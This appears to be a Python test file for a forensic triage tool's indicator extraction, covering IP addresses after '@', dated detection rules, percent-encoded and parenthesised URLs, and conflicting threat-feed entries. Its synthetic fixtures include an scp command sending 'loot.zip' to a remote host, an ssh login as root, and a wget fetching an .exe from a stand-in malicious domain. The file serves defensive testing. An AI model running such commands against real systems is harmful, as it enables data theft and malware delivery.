"""Hunt 8 (memory and network) regressions. Synthetic inputs only."""

from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path


def evidence_indicators(text: str) -> tuple[set[tuple[str, str]], dict[str, int]]:
    """Indicators and rejected-token counts of one evidence text field."""
    from rapidtriage.core.indicators import build_indicator_summary

    with tempfile.TemporaryDirectory() as tmp:
        path = Path(tmp) / "messages.json"
        path.write_text(json.dumps({"artifacts": [{"details": {"message": text}}]}), encoding="utf-8")
        result = build_indicator_summary({"outputs": {"artifacts_messages": str(path)}})
    return {(item["type"], item["value"]) for item in result["indicators"]}, result["summary"]["rejected_token_counts"]


class AddressAfterAtSignTests(unittest.TestCase):
    """HM-05: a public address after "@" (ssh/scp target, credentials in a URL) is an indicator."""

    def test_ssh_and_scp_targets_are_ip_indicators(self) -> None:
        found, _rejected = evidence_indicators("ssh root@45.33.32.156\nscp loot.zip admin@93.184.216.34:/tmp/\nnpm i left-pad@1.2.3.4")
        ips = {value for kind, value in found if kind == "ip"}
        self.assertEqual(ips, {"45.33.32.156", "93.184.216.34"})


class RuleDateOfMappedTimeTests(unittest.TestCase):
    """HM-06: a date condition reads the time the timeline takes from the row (sent_at of a mail)."""

    def test_dated_rule_matches_a_mail_by_its_sent_time(self) -> None:
        from rapidtriage.core.rules import annotate_artifacts_payload, parse_rule_set

        rules = parse_rule_set(
            Path("rules.json"),
            json.dumps([
                {"id": "dated", "domain": "evil-example.net", "date": {"after": "2024-02-29T00:00:00+00:00", "before": "2024-03-01T23:59:59+00:00"}},
                {"id": "too-late", "domain": "evil-example.net", "date": {"after": "2024-03-02T00:00:00+00:00"}},
                {"id": "undated", "domain": "evil-example.net"},
            ]),
        )
        payload = {"artifacts": [{"artifact_type": "email-message", "path": "a.eml", "details": {"sent_at": "2024-02-29T23:30:00+00:00", "body_preview": "http://pay.evil-example.net/x"}}]}
        annotate_artifacts_payload(payload, rules)
        self.assertEqual(sorted(payload["artifacts"][0]["matched_rules"]), ["dated", "undated"])


class PercentEncodedUrlTests(unittest.TestCase):
    """HM-07: lower-case percent-encoding after "%" is no printf conversion."""

    def test_encoded_urls_are_kept_and_templates_dropped(self) -> None:
        from rapidtriage.core.indicators.tokens import url_indicator_status

        for url in ("https://evil.example/%d0%bf%d1%80.exe", "https://evil.example/%u0441md.aspx", "https://evil.example/a%5cb"):
            with self.subTest(url=url):
                self.assertEqual(url_indicator_status(url), "accept")
        for url in ("http://evil.example/jk?c=%u", "https://evil.example/%s/x", "https://evil.example/id=%d&x=1"):
            with self.subTest(url=url):
                self.assertEqual(url_indicator_status(url), "format-template")


class UrlWithParenthesesTests(unittest.TestCase):
    """HM-08: a pair of parentheses in a URL path is part of the URL; a URL in parentheses ends before them."""

    def test_parenthesised_paths_stay_whole(self) -> None:
        found, _rejected = evidence_indicators(
            "wget https://evil.example/invoice(1).exe\n(see https://evil.example/plain) and https://wiki.example/Foo_(bar)."
        )
        urls = {value for kind, value in found if kind == "url"}
        self.assertEqual(urls, {"https://evil.example/invoice(1).exe", "https://evil.example/plain", "https://wiki.example/Foo_(bar)"})

    def test_worker_spans_are_extended_the_same_way(self) -> None:
        from collections import Counter

        from rapidtriage.core.indicators.extraction import collect_indicators_from_text

        text = "wget https://evil.example/invoice(1).exe"
        accumulator: dict = {}
        collect_indicators_from_text(text, accumulator, source={}, max_sources_per_indicator=5, rejections=Counter(), spans=[(0, 5, 33)])
        self.assertIn(("url", "https://evil.example/invoice(1).exe"), {(item["type"], item["value"]) for item in accumulator.values()})


class DuplicateFeedValueTests(unittest.TestCase):
    """HM-10: a value in two feeds keeps both listings and says that they disagree."""

    def test_second_feed_does_not_replace_the_first(self) -> None:
        from rapidtriage.core.indicators.ti_feeds import (
            load_ti_feeds,
            lookup_ti_enrichment,
        )

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "a.csv").write_text("type,value,classification\ndomain,dup.example,malicious-c2\ndomain,same.example,c2\n", encoding="utf-8")
            (root / "b.csv").write_text("type,value,classification\ndomain,dup.example,benign-cdn\ndomain,same.example,c2\n", encoding="utf-8")
            feeds, _sources = load_ti_feeds([root / "a.csv", root / "b.csv"])
        hit = lookup_ti_enrichment({"type": "domain", "value": "dup.example"}, feeds)
        self.assertEqual((hit["classification"], hit["feed_name"], hit["feed_conflict"]), ("malicious-c2", "a.csv", True))
        self.assertEqual([(row["classification"], row["feed_name"]) for row in hit["other_feed_rows"]], [("benign-cdn", "b.csv")])
        same = lookup_ti_enrichment({"type": "domain", "value": "same.example"}, feeds)
        self.assertEqual((same["feed_conflict"], [row["feed_name"] for row in same["other_feed_rows"]]), (False, ["b.csv"]))
